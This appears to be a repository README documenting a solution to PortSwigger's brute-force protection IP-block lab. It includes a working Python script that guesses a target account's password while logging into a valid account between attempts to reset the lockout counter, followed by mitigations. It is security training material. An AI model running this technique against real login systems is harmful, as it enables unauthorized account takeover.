PortSwigger — Broken Brute-Force Protection, IP Block

Overview

This repository documents my solution to the Broken Brute-Force Protection, IP Block lab from PortSwigger Web Security Academy.

The lab demonstrates how flawed brute-force protection mechanisms can allow an attacker to continue password-guessing attempts despite an IP-based blocking mechanism.

Vulnerability

The application implements a protection mechanism that temporarily blocks login attempts after multiple failed authentication attempts.

However, the mechanism contains a logic flaw: successfully logging into a different account resets the failed-attempt counter.

This makes it possible to alternate between login attempts against the target account and successful authentication with a valid account.

Methodology

Analyzed the login functionality using Burp Suite.

Identified the application's brute-force protection behavior.

Observed that repeated failed attempts triggered temporary blocking.

Tested whether a successful login using another account affected the failed-attempt counter.

Confirmed that logging in with the valid wiener account reset the counter.

Automated the process with Python using the requests library.

Identified the target account's password within the provided lab wordlist.

Proof of Concept

The following script automates the process in the authorized PortSwigger lab environment.

import requests
import time

LAB = "https://YOUR-LAB.web-security-academy.net"

session = requests.Session()

def login(username, password):
    response = session.post(
        f"{LAB}/login",
        data={
            "username": username,
            "password": password
        },
        allow_redirects=False,
        timeout=15
    )
    return response

with open("senhas.txt", "r", encoding="utf-8") as file:
    passwords = [line.strip() for line in file if line.strip()]

for attempt, password in enumerate(passwords, start=1):

    print(f"[{attempt}/{len(passwords)}] Testing password: {password}")

    target_response = login("carlos", password)

    if target_response.status_code == 302:
        if "id=carlos" in target_response.headers.get("Location", ""):
            print("[+] PASSWORD FOUND!")
            print(f"[+] Username: carlos")
            print(f"[+] Password: {password}")
            break

    reset_response = login("wiener", "peter")

    if reset_response.status_code != 302:
        print("[!] Unexpected response. Stopping execution.")
        break

    time.sleep(1)

Note: Replace YOUR-LAB with the hostname of your own active PortSwigger lab. The credentials and endpoints above are specific to the educational lab.

Results

<details> <summary>Successful exploitation</summary>

Target account: carlos

Valid password found: trustno1

Password attempts: 34

Valid account used to reset the counter: wiener

The lab was successfully completed.

</details>

Impact

In a real-world application, this type of vulnerability could weaken brute-force protections and increase the risk of account compromise.

An attacker may be able to continue guessing passwords despite the application's intended blocking mechanism.

Recommended Mitigations

Track failed login attempts per account, not only by IP address.

Avoid resetting one user's failed-attempt counter when another user successfully authenticates.

Implement progressive delays and rate limiting.

Monitor suspicious authentication patterns.

Implement Multi-Factor Authentication (MFA).

Key Learnings

Understanding authentication logic flaws.

Identifying weaknesses in brute-force protection.

Analyzing HTTP login requests and responses.

Automating authentication tests with Python.

Understanding how session and account state can affect security controls.

Disclaimer

This demonstration was performed exclusively in an authorized PortSwigger Web Security Academy lab environment.

This code is intended for educational purposes and authorized security testing only.
